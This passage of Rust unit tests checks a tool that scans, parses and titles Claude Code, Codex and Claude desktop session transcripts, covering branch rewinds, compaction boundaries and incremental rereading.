        let file = std::fs::File::create(sessions.join(format!("rollout-1-{id}.jsonl"))).unwrap();
        file.set_len(MAX_TRANSCRIPT_BYTES as u64 + 1).unwrap();
        drop(file);
        for _ in 0..2 {
            let mut store = Store::default();
            assert!(scan(&mut store).is_empty());
            assert_eq!(store.listed.len(), 1);
            assert_eq!(store.listed[0].turns[0].content, "hello");
        }
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn a_long_transcript_in_use_is_not_read_every_time() {
        let root = tmp_dir("in-use");
        let file = claude_file(&root, 1);
        // Reading a megabyte takes some milliseconds at least, which counts a hundredfold.
        std::fs::write(&file, claude_line("u1", "first") + &printed(32 << 20)).unwrap();
        let known = KnownTranscripts::default();
        let scan = || {
            let (mut found, _) = scan_folder(&root, ExternalAgentSource::ClaudeCode, &known);
            found.remove(0)
        };
        assert!(scan().is_read);
        append(&file, &claude_line("u2", "second"));
        let held = scan();
        assert!(!held.is_read);
        assert_eq!(held.title, "first");
        // Nobody has written for a while.
        set_mtime(&file, 1_000_000);
        let quiet = scan();
        assert!(quiet.is_read);
        assert_eq!(quiet.turns.len(), 2);
        assert!(!scan().is_read);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn what_is_known_survives_a_restart() {
        let root = tmp_dir("saved");
        std::fs::write(claude_file(&root, 1), claude_line("u1", "one")).unwrap();
        std::fs::write(claude_file(&root, 2), "{\"type\":\"summary\"}\n").unwrap();
        let claude = ExternalAgentSource::ClaudeCode;
        let known = KnownTranscripts::default();
        let (_, report) = scan_folder(&root, claude, &known);
        assert!(known.take_changed() && !known.take_changed());
        let saved = known.save(|source, id, mark| {
            assert!(source == "claude_code" && id.starts_with("aaaaaaaa") && mark == 1);
            Some("proof".into())
        });
        let saved = serde_json::to_string(&saved).unwrap();
        assert!(!saved.contains("\"content\"") && !saved.contains("\"one\""));
        let restart = |holds: bool| {
            let known = KnownTranscripts::default();
            known.restore(serde_json::from_str(&saved).unwrap(), |_, _, proof| {
                assert_eq!(proof, "proof");
                holds
            });
            assert!(!known.take_changed(), "nothing to save");
            let (found, again) = scan_folder(&root, claude, &known);
            assert_eq!(again, report);
            assert_eq!(found[0].title, if holds { "" } else { "one" });
            // Saved again, it is the same.
            let again = known.save(|_, _, _| Some("proof".into()));
            let again = serde_json::to_value(again).unwrap();
            let title = |saved: &Value| saved[0]["title"].clone();
            assert!(title(&again).is_string());
            assert_eq!(title(&again), title(&serde_json::from_str(&saved).unwrap()));
            known.reads()
        };
        assert_eq!(restart(true), 0);
        // The store has the chat no more. That the other file holds none is still true.
        assert_eq!(restart(false), 1);

        // Files that are gone are forgotten.
        std::fs::remove_file(claude_file(&root, 1)).unwrap();
        known.begin_scan();
        scan_folder(&root, claude, &known);
        known.drop_missing();
        assert_eq!(known.save(|_, _, _| None).len(), 1);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn folders_without_conversations_are_not_searched() {
        let root = tmp_dir("folders");
        let session = root.join("project/aaaaaaaa-0000-4000-8000-000000000001");
        for folder in ["subagents/deeper", "tool-results"] {
            std::fs::create_dir_all(session.join(folder)).unwrap();
        }
        for file in [
            "subagents/a.jsonl",
            "subagents/a.json",
            "tool-results/b.jsonl",
        ] {
            std::fs::write(session.join(file), "{}\n").unwrap();
        }
        std::fs::write(session.with_extension("jsonl"), "{}\n").unwrap();
        let mut found = TranscriptFiles::default();
        collect_jsonl_files(&root, 0, 5, &mut found);
        let files: Vec<_> = found.files.iter().map(|(path, _)| path.clone()).collect();
        assert_eq!(files, [session.with_extension("jsonl")]);
        assert_eq!(found.subagents, HashMap::from([(session, 1)]));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn codex_database_titles_reach_sessions_that_were_not_read_again() {
        let base = tmp_dir("codex-db");
        let sessions = base.join("sessions");
        std::fs::create_dir_all(&sessions).unwrap();
        let line = |id: &str, text: &str| {
            format!(
                "{{\"type\":\"session_meta\",\"payload\":{{\"id\":\"{id}\"}}}}\n\
                 {{\"role\":\"user\",\"content\":\"{text}\"}}\n"
            )
        };
        std::fs::write(sessions.join("r1.jsonl"), line("t1", "hello")).unwrap();
        // Known only from the database, outside the scanned folder.
        let moved = base.join("moved.jsonl");
        std::fs::write(&moved, line("t2", "moved")).unwrap();
        let db = rusqlite::Connection::open(base.join("state_5.sqlite")).unwrap();
        db.execute_batch(
            "CREATE TABLE threads (id TEXT, title TEXT, cwd TEXT, rollout_path TEXT);
             INSERT INTO threads VALUES ('t1', 'First', '/w/app', NULL);",
        )
        .unwrap();
        db.execute(
            "INSERT INTO threads VALUES ('t2', NULL, NULL, ?1)",
            [moved.to_string_lossy()],
        )
        .unwrap();
        let known = KnownTranscripts::default();
        let scan = || {
            let mut store = Store::default();
            let mut scan = Scan::new(Some(&known), &mut store);
            let threads = Arc::new(codex_threads(&base));
            let shape = codex_shape(&threads);
            let codex = ExternalAgentSource::CodexCli;
            let (_, mut report) = scan_transcript_directory(&sessions, codex, 9, &shape, &mut scan);
            scan_codex_leftovers(&base, &threads, &shape, &mut scan, &mut report);
            (store.listed, report)
        };
        let (first, report) = scan();
        assert_eq!(first.len(), 2);
        assert!(first.iter().all(|f| f.is_read));
        let (second, again) = scan();
        assert_eq!(again, report);
        assert!(second.iter().all(|f| !f.is_read));
        assert_eq!(second[0].title, "First");
        assert_eq!(second[0].folder, "app");

        db.execute("UPDATE threads SET title = 'Renamed' WHERE id = 't1'", [])
            .unwrap();
        let (mut third, _) = scan();
        let session = third.remove(0);
        assert!(session.is_read && !third[0].is_read);
        assert_eq!(session.title, "Renamed");
        assert_eq!(session.working_dir.as_deref(), Some("/w/app"));
        assert_eq!(session.turns.len(), 1);
        drop(db);
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn claude_desktop_transcripts_are_read_again_only_when_they_or_their_manifest_change() {
        let root = tmp_dir("desk-incremental");
        let tab = root.join("claude-code-sessions/org");
        let code = tab.join("local_s1/.claude/projects/p");
        let cowork = tab.join("local_s2");
        std::fs::create_dir_all(&code).unwrap();
        std::fs::create_dir_all(&cowork).unwrap();
        let manifest = |id: &str, title: &str| {
            std::fs::write(
                tab.join(format!("local_{id}.json")),
                format!(
                    "{{\"sessionId\":\"local_{id}\",\"title\":\"{title}\",\"cwd\":\"/w/{id}\"}}"
                ),
            )
            .unwrap();
        };
        manifest("s1", "Code");
        manifest("s2", "Work");
        std::fs::write(code.join("x1.jsonl"), claude_line("u1", "hello")).unwrap();
        std::fs::write(
            cowork.join("audit.jsonl"),
            "{\"role\":\"user\",\"content\":\"please\"}\n",
        )
        .unwrap();
        let known = KnownTranscripts::default();
        let scan = || {
            let mut store = Store::default();
            let mut scan = Scan::new(Some(&known), &mut store);
            let report = scan_claude_desktop(&root, 9, &unshaped(), &mut scan);
            store.listed.sort_by(|a, b| a.title.cmp(&b.title));
            (store.listed, report)
        };
        let (first, report) = scan();
        assert_eq!(first.len(), 2);
        assert!(first.iter().all(|f| f.is_read));
        assert_eq!(first[0].turns[0].content, "hello");
        assert_eq!(first[1].turns[0].content, "please");
        assert_eq!(
            (first[0].folder.as_str(), first[1].folder.as_str()),
            ("s1", "s2")
        );
        assert!(first.iter().all(|f| f.turns[0].timestamp.is_some()));
        let (second, again) = scan();
        assert_eq!(again, report);
        for (old, new) in first.iter().zip(second) {
            assert!(!new.is_read);
            assert_eq!(new.source, ExternalAgentSource::ClaudeApp);
            assert_eq!(new.external_session_id, old.external_session_id);
            assert_eq!((&new.title, &new.folder), (&old.title, &old.folder));
        }
        manifest("s2", "Work renamed");
        let (third, _) = scan();
        assert!(!third[0].is_read);
        assert!(third[1].is_read);
        assert_eq!(third[1].title, "Work renamed");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn the_claude_app_tells_which_sessions_are_one_chat() {
        let chat = |id: &str, meta: Value| ClaudeAppChat::of(&meta, id);
        let chats = [
            chat(
                "local_a",
                serde_json::json!({"cliSessionId": "a3", "priorCliSessionIds": ["a1", "b1"],
                       "givenUpCliSessionIds": ["a2", "a1"]}),
            ),
            chat(
                "local_b",
                serde_json::json!({"cliSessionId": "b1", "forkedFromSessionId": "local_a", "isArchived": true}),
            ),
            chat(
                "local_c",
                serde_json::json!({"cliSessionId": "", "givenUpCliSessionIds": ["c1", "c2"],
                       "forkedFromSessionId": "local_gone"}),
            ),
            chat(
                "local_d",
                serde_json::json!({"forkedFromSessionId": "local_d"}),
            ),
        ];
        let session = |id: &str, archived, part_of| AppSession {
            id: id.to_string(),
            archived,
            part_of,
        };
        let earlier = |of: &str| Some(AppPart::Earlier(of.to_string()));
        assert_eq!(
            claude_app_sessions(&chats),
            [
                session("a3", false, None),
                session("b1", true, Some(AppPart::Branch("a3".into()))),
                session("c2", false, None),
                session("local_d", false, None),
                session("a1", false, earlier("a3")),
                session("a2", false, earlier("a3")),
                session("c1", false, earlier("c2")),
            ]
        );
    }

    #[test]
    fn a_new_chat_is_named_after_its_first_line() {
        assert_eq!(
            chat_title("\n\n## Fix the  login\nIt fails."),
            "Fix the login"
        );
        let long = "Please look at the table of orders, find why it is slow and make it fast";
        assert_eq!(
            chat_title(long),
            "Please look at the table of orders, find why it is slow…"
        );
        assert_eq!(chat_title(&"x".repeat(80)), format!("{}…", "x".repeat(59)));
        assert_eq!(chat_title(&"ş".repeat(60)), "ş".repeat(60));
        assert_eq!(chat_title("  \n "), "");
        assert_eq!(chat_title("---\nname: x\n---"), "name: x");
        assert_eq!(chat_title(">\n> Hello"), "Hello");
    }

    #[test]
    fn the_end_of_a_long_transcript_does_not_change_what_only_the_whole_tells() {
        let root = tmp_dir("news");
        let file = claude_file(&root, 1);
        let own = "aaaaaaaa-0000-4000-8000-000000000001";
        let line = |uuid: &str, parent: &str| {
            let message = serde_json::json!({"role": "user", "content": uuid});
            let row = serde_json::json!({"type": "user", "uuid": uuid, "parentUuid": parent,
                "sessionId": own, "message": message});
            format!("{row}\n")
        };
        let name = |name: &str| {
            let row =
                serde_json::json!({"type": "custom-title", "sessionId": own, "customTitle": name});
            format!("{row}\n")
        };
        let ai = "{\"type\":\"ai-title\",\"aiTitle\":\"From the model\"}\n".to_string();
        let news = |known: &str, title: Option<&str>, parts: &[String]| {
            std::fs::write(&file, parts.concat()).unwrap();
            let is_known = |turn: &ImportedTurn| turn.content == known;
            let news = read_claude_code_news(&file, title, is_known).unwrap()?;
            let texts: Vec<_> = news.turns.into_iter().map(|t| t.content).collect();
            Some((texts.join(" "), news.title))
        };
        let is = |texts: &str, title: &str| Some((texts.to_string(), title.to_string()));
        let long = printed(LONG);
        let end = [line("b", "a"), line("c", "b")].concat();

        // The person's name for the session is before the part that is read.
        let named = [name("Billing"), long.clone(), end.clone(), ai.clone()];
        assert_eq!(news("b", Some("Billing"), &named), is("b c", ""));
        let unnamed = [long.clone(), end.clone(), ai.clone()];
        assert_eq!(
            news("b", Some("Old"), &unnamed),
            is("b c", "From the model")
        );
        let renamed = [long.clone(), end.clone(), name("New"), ai.clone()];
        assert_eq!(news("b", Some("Billing"), &renamed), is("b c", "New"));
        // What it is called without the name is not known here.
        let taken = [ai, long.clone(), end, name("")];
        assert_eq!(news("b", Some("Billing"), &taken), is("b c", ""));

        // "x" was taken back and "u" written instead: both go on from "a", which is too far away.
        let (x, y) = (line("x", "a"), line("y", "x"));
        let gone_back = [line("a", ""), long.clone(), x, y, line("u", "a")];
        assert_eq!(news("x", None, &gone_back), None);
        // A longer part shows it.
        assert_eq!(news("a", None, &gone_back), is("a u", ""));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_session_has_the_name_that_it_was_given() {
        let own = "11111111-1111-4111-8111-111111111111";
        let title = |rows: &[Value]| {
            let mut text = format!("{}\n", claude_line("u1", "hello"));
            for row in rows {
                text.push_str(&format!("{row}\n"));
            }
            let path = PathBuf::from(format!("/p/{own}.jsonl"));
            let session = parse_claude_code_jsonl_str(&path, &text);
            session.unwrap().unwrap().title
        };
        let custom = |id: &str, name: &str| serde_json::json!({"type": "custom-title", "sessionId": id, "customTitle": name});
        let ai = serde_json::json!({"type": "ai-title", "aiTitle": "From the model"});
        let first = custom("other", "Of the original");
        let mine = custom(own, " Mine ");
        assert_eq!(title(std::slice::from_ref(&ai)), "From the model");
        assert_eq!(title(&[mine.clone(), ai.clone()]), "Mine");
        assert_eq!(title(&[mine.clone(), first.clone(), ai.clone()]), "Mine");
        assert_eq!(title(&[first.clone(), ai.clone()]), "Of the original");
        assert_eq!(title(&[first, custom(own, "")]), "hello");
        assert_eq!(title(&[mine, custom(own, ""), ai]), "From the model");
    }

    #[test]
    fn injected_events_are_plumbing_but_real_prompts_are_not() {
        for injected in [
            "<task-notification>\n<task-id>b1</task-id>\n</task-notification>",
            "  <ci-monitor-event>checks failed</ci-monitor-event>",
            "<side-sessions-event>done</side-sessions-event>",
        ] {
            assert!(is_claude_plumbing(injected), "{injected}");
        }
        assert!(!is_claude_plumbing(
            "Fix the failing task-notification test"
        ));
        assert!(!is_claude_plumbing("Windowstada çalışabiliyor musun"));
    }

    // R2: meta rows, sidechain, slash-command plumbing, compaction summary, a response split over
    // rows with one message.id, thinking blocks and a truncated last line.
    #[test]
    fn claude_code_skips_meta_sidechain_and_merges_message_id() {
        let jsonl = [
            r#"{"type":"summary","summary":"Old summary","leafUuid":"x"}"#,
            r#"{"type":"user","uuid":"u0","parentUuid":null,"sessionId":"s-r2","cwd":"/home/u/app","isMeta":true,"message":{"role":"user","content":"Caveat: The messages below were generated by the user while running local commands. DO NOT respond."}}"#,
            r#"{"type":"user","uuid":"u0b","parentUuid":"u0","sessionId":"s-r2","message":{"role":"user","content":"<command-name>/clear</command-name>"}}"#,
            r#"{"type":"user","uuid":"u1","parentUuid":"u0b","sessionId":"s-r2","timestamp":"2026-05-01T10:00:00.000Z","message":{"role":"user","content":"Fix the login bug"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","sessionId":"s-r2","timestamp":"2026-05-01T10:00:02.000Z","message":{"id":"msg_1","role":"assistant","model":"claude-x","content":[{"type":"thinking","thinking":"hmm"}]}}"#,
            r#"{"type":"assistant","uuid":"a2","parentUuid":"a1","sessionId":"s-r2","message":{"id":"msg_1","role":"assistant","content":[{"type":"text","text":"Looking at auth.rs"}]}}"#,
            r#"{"type":"assistant","uuid":"a3","parentUuid":"a2","sessionId":"s-r2","message":{"id":"msg_1","role":"assistant","content":[{"type":"tool_use","name":"Read","input":{"file_path":"src/auth.rs"}}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":"a3","sessionId":"s-r2","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t","content":"fn login(){}"}]}}"#,
            r#"{"type":"assistant","uuid":"sc1","parentUuid":"u2","isSidechain":true,"sessionId":"s-r2","message":{"id":"msg_sc","role":"assistant","content":[{"type":"text","text":"SIDECHAIN subagent chatter"}]}}"#,
            r#"{"type":"user","uuid":"cs","parentUuid":"u2","isCompactSummary":true,"sessionId":"s-r2","message":{"role":"user","content":"This session is being continued from a previous conversation..."}}"#,
            r#"{"type":"assistant","uuid":"a4","parentUuid":"u2","sessionId":"s-r2","message":{"id":"msg_2","role":"assistant","content":[{"type":"text","text":"Fixed."}]}}"#,
            r#"{"type":"ai-title","aiTitle":"Fix login bug","sessionId":"s-r2"}"#,
            r#"{"type":"user","uuid":"u3","parentUuid":"a4","sessionId":"s-r2","message":{"role":"user","content":"trunc"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("s-r2.jsonl"), &jsonl)
            .unwrap()
            .unwrap();
        let shown: Vec<(String, String)> = s
            .turns
            .iter()
            .map(|t| (t.role.clone(), t.content.clone()))
            .collect();
        assert_eq!(
            shown,
            vec![
                ("user".to_string(), "Fix the login bug".to_string()),
                ("assistant".to_string(), "Looking at auth.rs".to_string()),
                ("assistant".to_string(), "Fixed.".to_string()),
            ]
        );
        assert_eq!(s.turns[1].tool_actions, vec!["Read".to_string()]);
        assert_eq!(s.turns[1].key.as_deref(), Some("cc:msg_1"));
        assert_eq!(s.title, "Fix login bug", "ai-title beats the first prompt");
        assert_eq!(s.bad_lines, 1);
        assert_eq!(s.working_dir.as_deref(), Some("/home/u/app"));
        assert_eq!(s.touched_files, vec!["src/auth.rs".to_string()]);
    }

    fn claude_session(rows: &[Value]) -> ImportedAgentSession {
        let rows: Vec<String> = rows.iter().map(Value::to_string).collect();
        let session = parse_claude_code_jsonl_str(Path::new("x.jsonl"), &rows.join("\n"));
        session.unwrap().unwrap()
    }

    /// A row that follows another one, or none.
    fn claude_row(kind: &str, id: &str, parent: &str, content: Value) -> Value {
        serde_json::json!({"type": kind, "uuid": id,
            "parentUuid": Some(parent).filter(|parent| !parent.is_empty()),
            "message": {"id": id, "role": kind, "content": content}})
    }

    #[test]
    fn what_was_written_while_claude_worked_is_shown() {
        let queued = |id: &str, parent: &str, prompt: Value| {
            serde_json::json!({"type": "attachment", "uuid": id, "parentUuid": parent,
                "attachment": {"type": "queued_command", "prompt": prompt, "commandMode": "prompt"}})
        };
        let mut news = queued(
            "q3",
            "q2",
            "<task-notification>x</task-notification>".into(),
        );
        let parts = serde_json::json!([
            {"type": "text", "text": "and this"},
            {"type": "image", "source": {"data": "x"}},
        ]);
        let tool = serde_json::json!([{"type": "tool_use", "name": "Read", "input": {}}]);
        let mut rows = vec![
            claude_row("user", "u1", "", "one".into()),
            claude_row("assistant", "a1", "u1", tool),
            queued("q1", "a1", "in TypeScript please".into()),
            queued("q2", "q1", parts),
            news.clone(),
            claude_row("assistant", "a2", "q3", "Done".into()),
            queued("q4", "a2", "thanks".into()),
        ];
        let session = claude_session(&rows);
        let shown = [
            "one",
            "Tools run: Read",
            "in TypeScript please",
            "and this",
            "Done",
            "thanks",
        ];
        assert_eq!(texts_of(&session), shown);
        let roles: Vec<_> = session.turns.iter().map(|t| t.role.as_str()).collect();
        let user = "user";
        assert_eq!(roles, [user, "assistant", user, user, "assistant", user]);
        assert_eq!(session.turns[2].key.as_deref(), Some("cc:q1"));

        // News of the program with words that are not known as such.
        news["attachment"]["prompt"] = "Something ended".into();
        news["attachment"]["commandMode"] = "task-notification".into();
        rows[4] = news;
        assert_eq!(texts_of(&claude_session(&rows)), shown);
    }

    #[test]
    fn that_the_person_stopped_claude_is_no_message() {
        let note = |text: &str| serde_json::json!([{"type": "text", "text": text}]);
        let session = claude_session(&[
            claude_row("user", "u1", "", "one".into()),
            claude_row("user", "u2", "u1", note("[Request interrupted by user]")),
            claude_row("user", "u3", "u2", "two".into()),
            claude_row(
                "user",
                "u4",
                "u3",
                note("[Request interrupted by user for tool use]"),
            ),
        ]);
        assert_eq!(texts_of(&session), ["one", "two"]);
    }

    #[test]
    fn a_slash_command_is_a_message_when_claude_answers_it() {
        let own = "<command-message>fix</command-message>\n<command-name>/fix</command-name>\n\
                   <command-args>the login page\nis empty</command-args>";
        let init = "<command-name>/init</command-name>\n<command-message>init</command-message>\n\
                    <command-args></command-args>";
        let model = "<command-name>/model</command-name>\n<command-args>opus</command-args>";
        let printed = "<local-command-stdout>Set model to opus</local-command-stdout>";
        let mut body = claude_row("user", "m1", "c1", "Fix this: the login page".into());
        body["isMeta"] = true.into();
        let session = claude_session(&[
            claude_row("user", "c1", "", own.into()),
            body,
            claude_row("assistant", "a1", "m1", "Fixed".into()),
            claude_row("user", "c2", "a1", model.into()),
            claude_row("user", "p2", "c2", printed.into()),
            claude_row("user", "c3", "p2", model.into()),
            claude_row("user", "u3", "c3", "Thanks".into()),
            claude_row("assistant", "a3", "u3", "Welcome".into()),
            claude_row("user", "c4", "a3", init.into()),
            claude_row("assistant", "a4", "c4", "Looked around".into()),
            claude_row("user", "c5", "a4", init.into()),
        ]);
        assert_eq!(
            texts_of(&session),
            [
                "/fix the login page\nis empty",
                "Fixed",
                "Thanks",
                "Welcome",
                "/init",
                "Looked around"
            ]
        );
        assert_eq!(session.turns[0].key.as_deref(), Some("cc:c1"));
        assert_eq!(session.turns[0].role, "user");
        assert!(session.title.starts_with("/fix the login page"));
    }

    #[test]
    fn claude_code_title_falls_back_to_first_real_prompt_not_plumbing() {
        let jsonl = [
            r#"{"type":"user","uuid":"u0","isMeta":true,"message":{"content":"Caveat: The messages below were generated by the user while running local commands."}}"#,
            r#"{"type":"user","uuid":"u1","message":{"content":"Add rate limiting"}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("x.jsonl"), &jsonl)
            .unwrap()
            .unwrap();
        assert_eq!(s.title, "Add rate limiting");
        assert_eq!(s.turns.len(), 1);
    }

    #[test]
    fn titles_skip_attached_files() {
        let title = title_from_text;
        assert_eq!(
            title(r"@[c:\Users\me\a b.pdf] @[/x/y.md] Read this"),
            "Read this"
        );
        assert_eq!(title(r"@[c:\Users\me\a b.pdf]"), "a b.pdf");
        assert_eq!(title("@[not closed"), "@[not closed");
        assert_eq!(title("See @[/x/y.md]"), "See @[/x/y.md]");
    }

    #[test]
    fn titles_skip_wrappers_and_mirk_replayed_context() {
        assert_eq!(
            title_from_text("  Fix the login bug\nmore"),
            "Fix the login bug"
        );
        assert_eq!(
            title_from_text("<session_context>\ncwd: C:/x\n</session_context>\n\nAdd dark mode"),
            "Add dark mode"
        );
        assert_eq!(
            title_from_text(
                "<pasted_content id=\"10f2\">\nRelease notes v2\nline\n</pasted_content>"
            ),
            "Release notes v2"
        );
        assert_eq!(
            title_from_text(
                "Below are the previous conversation turns in this project. Without repeating earlier steps, directly fulfil the latest user request:\n\n[User]: hi\n\n[Agent]: hello\n\n[New request]: Write the README"
            ),
            "Write the README"
        );
        assert_eq!(
            title_from_text(
                "Background (from the session that started this one):\n\nPort the router fix"
            ),
            "Port the router fix"
        );
        // Ordinary text that happens to start with a tag is kept.
        assert_eq!(
            title_from_text("<div> is not centred"),
            "<div> is not centred"
        );
    }

    #[test]
    fn claude_code_follows_parent_uuid_active_branch() {
        // u1 -> a1 -> u2(old prompt) -> a2(old answer); the user rewound and edited: u1 -> a1 -> u2b -> a2b
        let jsonl = [
            r#"{"type":"user","uuid":"u1","parentUuid":null,"message":{"content":"first"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","content":[{"type":"text","text":"answer one"}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":"a1","message":{"content":"old second prompt"}}"#,
            r#"{"type":"assistant","uuid":"a2","parentUuid":"u2","message":{"id":"m2","content":[{"type":"text","text":"old answer"}]}}"#,
            r#"{"type":"user","uuid":"u2b","parentUuid":"a1","message":{"content":"edited second prompt"}}"#,
            r#"{"type":"assistant","uuid":"a2b","parentUuid":"u2b","message":{"id":"m3","content":[{"type":"text","text":"new answer"}]}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("b.jsonl"), &jsonl)
            .unwrap()
            .unwrap();
        let texts: Vec<&str> = s.turns.iter().map(|t| t.content.as_str()).collect();
        assert_eq!(
            texts,
            ["first", "answer one", "edited second prompt", "new answer"]
        );
    }

    #[test]
    fn claude_code_keeps_history_before_a_compaction_break() {
        // The first row after a compaction has parentUuid null: older rows are disconnected from
        // the active chain and must stay.
        let jsonl = [
            r#"{"type":"user","uuid":"u1","parentUuid":null,"message":{"content":"before compaction"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","content":[{"type":"text","text":"ok"}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":null,"message":{"content":"after compaction"}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("c.jsonl"), &jsonl)
            .unwrap()
            .unwrap();
        assert_eq!(s.turns.len(), 3);
    }

    /// Found in real transcripts: nothing of it was taken back.
    #[test]
    fn an_answer_beside_the_branch_that_goes_on_is_no_old_one() {
        let texts = |rows: &[Value]| {
            let turns = claude_session(rows).turns.into_iter();
            turns.map(|turn| turn.content).collect::<Vec<_>>()
        };
        let row = |kind: &str, uuid: &str, parent: &str, second: u8, content: Value| {
            let mut row = claude_row(kind, uuid, parent, content);
            row["timestamp"] = format!("2026-12-20T10:00:{second:02}.000Z").into();
            row
        };
        let result = || serde_json::json!([{"type": "tool_result", "content": "ok"}]);
        // The result of a tool goes on from where the words before it do.
        let shown = texts(&[
            row("user", "u1", "", 1, "one".into()),
            row("assistant", "a1", "u1", 2, "I look".into()),
            row("assistant", "a2", "a1", 3, "and read".into()),
            row("user", "r1", "a1", 4, result()),
            row("assistant", "a3", "r1", 5, "Done".into()),
        ]);
        assert_eq!(shown, ["one", "I look", "and read", "Done"]);
        // The note at the end of a turn does, and the person goes on from the note.
        let mut note = row("system", "s1", "a1", 4, "".into());
        note["subtype"] = "turn_duration".into();
        let shown = texts(&[
            row("user", "u1", "", 1, "one".into()),
            row("assistant", "a1", "u1", 2, "I look".into()),
            row("assistant", "a2", "a1", 3, "Done".into()),
            note,
            row("user", "u2", "s1", 9, "two".into()),
        ]);
        assert_eq!(shown, ["one", "I look", "Done", "two"]);
        // The person wrote while Claude was still answering.
        let late = |second: u8| {
            texts(&[
                row("user", "u1", "", 1, "one".into()),
                row("assistant", "a1", "u1", 2, "I look".into()),
                row("assistant", "a2", "a1", 8, "Done".into()),
                row("user", "u2", "a1", second, "two".into()),
            ])
        };
        assert_eq!(late(5), ["one", "I look", "Done", "two"]);
        assert_eq!(late(9), ["one", "I look", "two"], "here it was taken back");
        // Also with a picture instead of words.
        let shown = texts(&[
            row("user", "u1", "", 1, "one".into()),
            row("assistant", "a1", "u1", 2, "I look".into()),
            row("user", "u2", "a1", 3, "wrong".into()),
            row(
                "user",
                "u3",
                "a1",
                4,
                serde_json::json!([{"type": "image", "source": {"data": "x"}}]),
            ),
            row("assistant", "a3", "u3", 5, "A cat".into()),
        ]);
        assert_eq!(shown, ["one", "I look", "A cat"]);
    }

    #[test]
    fn what_was_taken_back_before_a_compaction_stays_away() {
        let compacted = r#"{"type":"system","subtype":"compact_boundary","uuid":"b","parentUuid":null,"logicalParentUuid":"a2b"}"#;
        let jsonl = [
            r#"{"type":"user","uuid":"u1","parentUuid":null,"message":{"content":"first"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","content":[{"type":"text","text":"one"}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":"a1","message":{"content":"old"}}"#,
            r#"{"type":"assistant","uuid":"a2","parentUuid":"u2","message":{"id":"m2","content":[{"type":"text","text":"old answer"}]}}"#,
            r#"{"type":"user","uuid":"u2b","parentUuid":"a1","message":{"content":"new"}}"#,
            r#"{"type":"assistant","uuid":"a2b","parentUuid":"u2b","message":{"id":"m3","content":[{"type":"text","text":"new answer"}]}}"#,
            compacted,
            r#"{"type":"user","uuid":"u3","parentUuid":"b","message":{"content":"after"}}"#,
        ];
        let texts = |rows: &[&str]| {
            let raw = rows.join("\n");
            let read = parse_claude_code_jsonl_str(Path::new("c.jsonl"), &raw);
            let turns = read.unwrap().unwrap().turns.into_iter();
            turns.map(|t| t.content).collect::<Vec<_>>().join("|")
        };
        assert_eq!(texts(&jsonl), "first|one|new|new answer|after");
        // The second compaction names a row of a part that was written once more. What is between
        // the two, and before the first, was not taken back.
        let mut replayed = jsonl.to_vec();
        replayed.extend([
            r#"{"type":"assistant","uuid":"a3","parentUuid":"u3","message":{"id":"m4","content":[{"type":"text","text":"fine"}]}}"#,
            jsonl[0],
            jsonl[1],
            r#"{"type":"system","subtype":"stop_hook_summary","uuid":"h","parentUuid":"a1"}"#,
            r#"{"type":"system","subtype":"compact_boundary","uuid":"b2","parentUuid":null,"logicalParentUuid":"h"}"#,
            r#"{"type":"user","uuid":"u4","parentUuid":"b2","message":{"content":"last"}}"#,
        ]);
        let all = "first|one|new|new answer|after|fine|last";
        // What was taken back before the first one is not known here either.
        let shown = texts(&replayed);
        assert_eq!(shown.replace("old|old answer|", ""), all);
        // The file ends with the part that was written once more.
        let shown = texts(&replayed[..11]);
        assert_eq!(
            shown.replace("old|old answer|", ""),
            all.replace("|last", "")
        );
        // One that names the end of what was said since the first is no reason for doubt.
        let sure =
            replayed[12].replace(r#""logicalParentUuid":"h""#, r#""logicalParentUuid":"a3""#);
        let second = [&jsonl[..], &[replayed[8], &sure, replayed[13]]].concat();
        assert_eq!(texts(&second), all);
        // It names a message that is not there: nothing tells what was taken back.
        let cut = [&jsonl[..5], &jsonl[6..]].concat();
        assert!(texts(&cut).starts_with("first|one|"));
    }

    // R4: the file name (a UUID) is the session id even if rows inside carry another sessionId.
    #[test]
    fn claude_code_session_id_comes_from_uuid_file_name() {
        let root = tmp_dir("r4");
        let proj = root.join("-home-u-app");
        std::fs::create_dir_all(&proj).unwrap();
        let id = "11111111-2222-4333-8444-555555555555";
        let f = proj.join(format!("{id}.jsonl"));
        std::fs::write(
            &f,
            r#"{"type":"user","uuid":"u1","sessionId":"99999999-2222-4333-8444-555555555555","message":{"content":"hi"}}"#,
        )
        .unwrap();
        let s = parse_claude_code_jsonl_file(&f).unwrap().unwrap();
        assert_eq!(s.external_session_id, id);
        assert_eq!(
            s.resume_cmd.as_deref(),
            Some(format!("claude --resume {id}").as_str())
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    // R5: legacy Codex rollouts of the same day must not collapse into one thread id, and the
    // user_instructions preamble must not become the title.
    #[test]
    fn codex_filters_user_instructions_and_legacy_uses_first_line_id() {
        let new_fmt = [
            r#"{"timestamp":"2026-05-07T10:00:00Z","type":"session_meta","payload":{"id":"cdx-new-1","cwd":"/w/proj"}}"#,
            r#"{"timestamp":"2026-05-07T10:00:01Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"<user_instructions>\nAGENTS.md contents</user_instructions>"}]}}"#,
